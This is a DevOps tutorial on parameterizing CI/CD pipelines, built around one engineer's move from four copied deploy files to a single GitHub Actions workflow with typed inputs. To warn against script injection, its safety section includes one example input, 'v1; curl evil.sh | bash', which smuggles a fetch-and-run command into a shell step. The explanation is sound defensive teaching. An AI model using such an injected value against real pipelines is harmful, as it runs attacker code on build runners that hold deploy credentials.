# Parameterization

*CI/CD › Environment Management*

Source: https://algorithmxlr8.io/devops/engineering/home/topic/ci-cd-parameterization

Kartik was a DevOps engineer at a logistics startup in Pune whose rider app handled about 60,000 deliveries a day. The deploy setup had grown one copy at a time. There was `deploy-dev.yml`, then `deploy-qa.yml`, then `deploy-staging.yml` and finally `deploy-prod.yml`, each around 190 lines and about 95% identical. Whenever something changed, someone had to edit four files and hope they matched.

In March the team added `--wait --timeout 5m` to the Helm command so a deploy would fail if the new pods never became healthy. The change went into three files. Nobody touched `deploy-prod.yml`. Two weeks later a release with a missing environment variable went out, the prod pods crash looped, and the pipeline still showed a green tick because it never waited. For 34 minutes about 2,300 riders could not mark deliveries as done, and the company paid roughly ₹4.1 lakh in late delivery penalties to its retail partners. In the review Kartik said the real bug was not the variable. It was having four pipelines that were supposed to be one.

![Map of this topic. At the top is Parameterization. Below it are six parts: the idea, one pipeline for many targets. Where values come from, the form, the CLI, the branch or a caller. Other tools, GitLab, Jenkins and Azure. Typed inputs, choice, string and boolean. Safe use, validate and pass through env. And interview questions, what they really ask.](../images/ci-cd-parameterization/1796033944294-793974005.png)

*A quick map of what this topic covers. Each part gets its own section below.*

---

## 1. What Parameterization Means

> 💡 **In one line**
> 
> Parameterization means writing a pipeline once with named, typed inputs such as the target environment or the image tag, and supplying the actual values each time it runs, so one definition serves every environment instead of one copy per environment.

In the earlier topics of this module you kept environment values in variables, secrets and configuration files. Parameterization is the pipeline level version of the same idea. The *steps* stay fixed. The *values* that change between runs become parameters.

A good parameter answers a question that genuinely differs per run: where are we deploying, which version, should migrations run first. Everything else stays hardcoded and reviewed in Git like normal code.

> If two pipeline files differ only in a few values, they are one pipeline with parameters.

---

## 2. How a Parameter Flows Through a Run

On GitHub Actions the most common way to declare parameters is the `workflow_dispatch` trigger with an `inputs` block. When someone starts the workflow, GitHub checks the values against the types you declared before any job starts.

![Flow of one parameterized run from top to bottom. Someone starts a run from the form, the gh CLI or the API. The inputs are checked for type, allowed options and required fields, highlighted in yellow. The run gets its values, for example environment equals staging. The environment scope then supplies the staging vars and secrets, also in yellow. Finally the same steps run, a helm deploy into the rider-staging namespace, shown in black.](../images/ci-cd-parameterization/1796033945605-661594673.png)

*The steps never change. Only the values and the environment scope do.*

- **Declare:** each input has a name, a type and either a default or `required: true`.
- **Supply:** a person fills the Run workflow form, or a script calls `gh workflow run` or the REST API.
- **Check:** GitHub rejects a value that is not in a `choice` list or a missing required input before a runner is used.
- **Use:** jobs read values as `${{ inputs.name }}`, and the `environment` key pulls in that environment's own variables and secrets.

---

## 3. Kartik's Single Deploy Workflow

This is the file that replaced the four copies. It lives at `.github/workflows/deploy.yml`.

```yaml
name: deploy
run-name: Deploy ${{ inputs.image_tag }} to ${{ inputs.environment }}

on:
  workflow_dispatch:
    inputs:
      environment:
        description: Target environment
        type: choice
        options: [dev, qa, staging, production]
        default: dev
      image_tag:
        description: Image tag, for example v2.14.0
        type: string
        required: true
      run_migrations:
        description: Run database migrations first
        type: boolean
        default: false

permissions:
  contents: read
  id-token: write

jobs:
  deploy:
    runs-on: ubuntu-24.04
    environment: ${{ inputs.environment }}
    concurrency: deploy-${{ inputs.environment }}
    env:
      TARGET_ENV: ${{ inputs.environment }}
      IMAGE_TAG: ${{ inputs.image_tag }}
      REPLICAS: ${{ vars.REPLICAS }}
    steps:
      - uses: actions/checkout@v4

      - name: Check the tag format
        run: |
          if [[ ! "$IMAGE_TAG" =~ ^v[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
            echo "::error::image_tag must look like v1.2.3, got '$IMAGE_TAG'"
            exit 1
          fi

      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: ${{ vars.DEPLOY_ROLE_ARN }}
          aws-region: ap-south-1

      - name: Connect to the cluster
        run: aws eks update-kubeconfig --name "${{ vars.CLUSTER_NAME }}" --region ap-south-1

      - name: Run migrations
        if: inputs.run_migrations
        run: ./scripts/migrate.sh "$TARGET_ENV"

      - name: Deploy with Helm
        run: |
          helm upgrade --install rider-api ./chart \
            --namespace "rider-$TARGET_ENV" \
            --values "chart/values-$TARGET_ENV.yaml" \
            --set image.tag="$IMAGE_TAG" \
            --set replicaCount="$REPLICAS" \
            --wait --timeout 5m
```

*One workflow, three typed inputs, and the environment name picks the right scope, namespace and values file.*

- **`type: choice`:** the form shows a dropdown, and any value outside the list is refused. A typo like `prod` can never reach the deploy step.
- **`type: boolean`:** becomes a checkbox. Here it switches the migration step on or off with `if: inputs.run_migrations`.
- **`environment`:** links the job to the GitHub environment with the same name, so `vars.REPLICAS`, `vars.DEPLOY_ROLE_ARN` and secrets come from that environment, and production can require a reviewer.
- **`concurrency`:** two deploys to the same environment queue instead of racing, while staging and qa can still run side by side.
- **`run-name`:** puts the parameters in the run title, so the Actions page reads like a deploy log.
- **`env` block:** the inputs are copied into environment variables and the shell reads `$IMAGE_TAG`. That is the safe way to use free text inputs, as section 6 explains.

---

## 4. Running It With Different Values

The same workflow can be started from the Actions tab using the Run workflow button, or from a terminal with the GitHub CLI. Each `-f` flag sets one input.

```bash
gh workflow run deploy.yml -f environment=staging -f image_tag=v2.14.0 -f run_migrations=true
gh run list --workflow deploy.yml --limit 3
```

*Start a staging deploy, then list the latest runs of this workflow.*

On a laptop with GitHub CLI 2.x the output looks something like this; your run IDs and times will differ.

```plaintext
✓ Created workflow_dispatch event for deploy.yml at main

STATUS  TITLE                         WORKFLOW  BRANCH  EVENT              ID           ELAPSED  AGE
*       Deploy v2.14.0 to staging     deploy    main    workflow_dispatch  12087345120  41s      about 1 minute ago
✓       Deploy v2.13.2 to production  deploy    main    workflow_dispatch  12079911873  4m02s    about 2 days ago
✓       Deploy v2.14.0 to qa          deploy    main    workflow_dispatch  12079532006  3m37s    about 2 days ago
```

Notice how `run-name` pays off: the history shows exactly which version went where. Inside the staging run, the Helm step prints this once the pods are ready.

```plaintext
Release "rider-api" has been upgraded. Happy Helming!
NAME: rider-api
LAST DEPLOYED: Mon Nov 30 11:42:18 2026
NAMESPACE: rider-staging
STATUS: deployed
REVISION: 87
TEST SUITE: None
```

If someone passes `-f image_tag=latest`, the tag check step fails in a second with *image_tag must look like v1.2.3, got 'latest'*, before anything touches the cluster.

---

## 5. Where Parameter Values Come From

A person typing into a form is only one source. In a mature pipeline most values are derived automatically, and manual input is kept for the cases that need a human decision.

![Sources and targets of one parameterized pipeline. The top row has three sources side by side: manual input from the Run workflow form, the branch name where main means staging, and a calling workflow that passes with values. All three feed into one deploy.yml that reads inputs.environment, highlighted in yellow. The bottom row has three targets: dev and qa, small and cheap. Staging, a production sized copy. And production, which needs approval, shown in black.](../images/ci-cd-parameterization/1796033946646-141618284.png)

*Many ways in, one definition, many targets.*

Here the branch decides the target. A push to `main` goes to staging and a push to a `release/` branch goes to qa. The deploy job itself is the same steps moved into a reusable workflow, a topic covered later in this course.

```yaml
name: auto-deploy

on:
  push:
    branches: [main, "release/**"]

jobs:
  pick:
    runs-on: ubuntu-24.04
    outputs:
      target: ${{ steps.choose.outputs.target }}
    steps:
      - id: choose
        run: |
          case "$GITHUB_REF_NAME" in
            main) echo "target=staging" >> "$GITHUB_OUTPUT" ;;
            release/*) echo "target=qa" >> "$GITHUB_OUTPUT" ;;
            *) echo "::error::no target for $GITHUB_REF_NAME"; exit 1 ;;
          esac

  deploy:
    needs: pick
    uses: ./.github/workflows/deploy-reusable.yml
    with:
      environment: ${{ needs.pick.outputs.target }}
      image_tag: sha-${{ github.sha }}
```

*The branch name becomes the environment parameter, and the commit SHA becomes the image tag.*

> **Note**
> 
> Production still goes through the manual `deploy.yml` with an approval on the production environment. Automatic parameters for lower environments, a deliberate human choice for production, is a common and sensible split.

---

## 6. Using Parameters Safely

A parameter is input, and input can be wrong or hostile. Three habits keep it safe.

1. **Prefer closed types:** use `choice` and `boolean` wherever possible. A dropdown cannot be mistyped.
2. **Validate free text:** check strings like tags and versions against a pattern in the first step, as the tag check above does.
3. **Never paste inputs into scripts:** writing `run: echo ${{ inputs.image_tag }}` places the raw text inside the shell script before it runs, so a value like `v1; curl evil.sh | bash` becomes a command. Copy it into `env` and use `"$IMAGE_TAG"` instead.
4. **Let the environment hold secrets:** never make a password or token a parameter. Inputs are visible in the run, while secrets attached to the environment are masked.
5. **Protect the dangerous values:** add required reviewers to the `production` environment so choosing it from the dropdown still needs a second person.

> 💡 **Parameters versus variables**
> 
> A variable answers "what is true for this environment", such as replica count or cluster name, and it is stored once in settings. A parameter answers "what do we want this particular run to do", such as which tag to ship. Kartik keeps the first kind in GitHub environments and only the second kind in the dropdown.

---

## 7. The Same Idea in Other CI Tools

| Tool | Where you declare it | How the pipeline reads it | How you pass a value |
|---|---|---|---|
| GitHub Actions | `on.workflow_dispatch.inputs` or `on.workflow_call.inputs` | `${{ inputs.environment }}` | Run workflow form, `gh workflow run -f`, REST API, `with:` from a caller |
| GitLab CI/CD | `spec:inputs` header above `---` | `$[[ inputs.environment ]]` | Run pipeline form, pipelines API, `include` with `inputs:` |
| Jenkins | `parameters { choice(...) string(...) }` in the Jenkinsfile | `params.ENVIRONMENT` | Build with Parameters page, `buildWithParameters` URL |
| Azure Pipelines | Top level `parameters:` with `type` and `values` | `${{ parameters.environment }}` | Run pipeline panel, `az pipelines run --parameters` |

GitLab can declare typed inputs with allowed options and a regex in the spec header of a CI file. Here is the GitLab version of Kartik's deploy job.

```yaml
spec:
  inputs:
    environment:
      options: [dev, qa, staging, production]
      default: dev
    image_tag:
      regex: ^v\d+\.\d+\.\d+$
---
deploy:
  stage: deploy
  image: alpine/helm:3.16.4
  environment: $[[ inputs.environment ]]
  script:
    - helm upgrade --install rider-api ./chart
      --namespace "rider-$[[ inputs.environment ]]"
      --values "chart/values-$[[ inputs.environment ]].yaml"
      --set image.tag="$[[ inputs.image_tag ]]"
      --wait --timeout 5m
```

*Inputs without a default are mandatory. A value that breaks the regex stops the pipeline from being created at all.*

---

## 8. Common Myths

**✅ Pros**

- Reality: a few well chosen inputs make one pipeline easier to maintain than four copies.
- Reality: choice inputs and environment approvals make parameterized deploys safer than separate files.
- Reality: environment specific values belong in environment variables; parameters carry only per run decisions.
- Reality: most values should be derived from the branch or tag, with manual input kept for real decisions.

**❌ Cons**

- Myth: parameters make pipelines complicated, so copying files is simpler.
- Myth: one pipeline for all environments means anyone can deploy to production by mistake.
- Myth: every value that differs per environment should be a parameter.
- Myth: parameterized pipelines always need someone to type values in.

---

## 9. Mistakes Beginners Make

| Mistake | What goes wrong | Do this instead |
|---|---|---|
| Keeping one workflow file per environment | A fix lands in three files and misses the fourth, like Kartik's missing wait flag | One workflow with an environment input |
| Using a free text string for the environment | `prod`, `Prod` and `production` all get tried | Use `type: choice` with a fixed list |
| Putting `${{ inputs.x }}` straight into `run:` | Script injection through a crafted value | Copy inputs into `env` and quote `"$VAR"` |
| Passing secrets as inputs | The value shows up in the run and its logs | Store secrets in the environment and read `secrets.NAME` |
| Adding a parameter for every setting | A form with 15 fields that nobody fills correctly | Parameterize only per run decisions, keep the rest as variables |

---

## 10. Interview Questions on This Topic

Interviewers use this topic to check whether you have maintained real pipelines or only read about them.

| Question | What a strong answer includes |
|---|---|
| What is pipeline parameterization? | One definition, typed inputs supplied per run, no copies per environment |
| Parameters versus variables? | Per run decision versus per environment fact, where each is stored |
| How do you stop a bad value? | Choice types, regex or a validation step, approvals on production |
| Any security risk with inputs? | Script injection in run steps, use env, never pass secrets as inputs |
| How do you deploy one build to many environments? | Same artifact, environment as input, environment scoped vars and secrets |

#### A weak answer and a strong one

> Parameterization is when you use variables in the pipeline so you can change things.

> It means one pipeline definition with typed inputs, for example a choice of environment and an image tag, supplied each time it runs. In GitHub Actions I declare them under workflow_dispatch inputs and bind the job to a matching environment, so vars and secrets come from that scope and production needs approval. I validate free text inputs and pass them through env to avoid script injection. We replaced four deploy files with one this way, and a missed fix in the prod copy cannot happen any more.

The strong answer separates inputs from environment values, mentions validation and security, and finishes with a real result.

---

## 11. Try This Today

This takes about 25 minutes and is free on a public GitHub repository.

1. Create a public repository and add `.github/workflows/hello.yml` with a `workflow_dispatch` trigger and three inputs: a `choice` called `environment`, a required `string` called `version` and a `boolean` called `dry_run`.
2. Add one job that copies the inputs into `env` and runs `echo "Deploying $VERSION to $TARGET_ENV, dry run $DRY_RUN"`.
3. Add a step that fails unless `$VERSION` matches `^v[0-9]+\.[0-9]+\.[0-9]+$`.
4. Under Settings, Environments, create `staging` and `production`, give each a different `REPLICAS` variable, and add yourself as a required reviewer on production.
5. Run it from the Actions tab, then with `gh workflow run hello.yml -f environment=staging -f version=v1.0.0`, then with `version=latest`, and compare the three runs.

Kartik's team now has one deploy workflow. The wait flag, the smoke test and every later fix land once and reach all four environments together. Three months on, nobody has asked which deploy file is the right one.

---

## 12. Key Takeaways

- Parameterization turns near identical pipeline copies into one definition with typed inputs.
- Prefer `choice` and `boolean` inputs, and validate free text such as tags against a pattern.
- Bind the job to an environment so variables, secrets and approvals come from that scope, not from the input.
- Copy inputs into `env` before shell steps use them, and never pass secrets as parameters.
- Derive values from the branch or a calling workflow where you can, and keep manual input for real decisions.
- Next up is **Environment Separation**, which explains how one parameterized pipeline still keeps dev, staging and production cleanly apart.
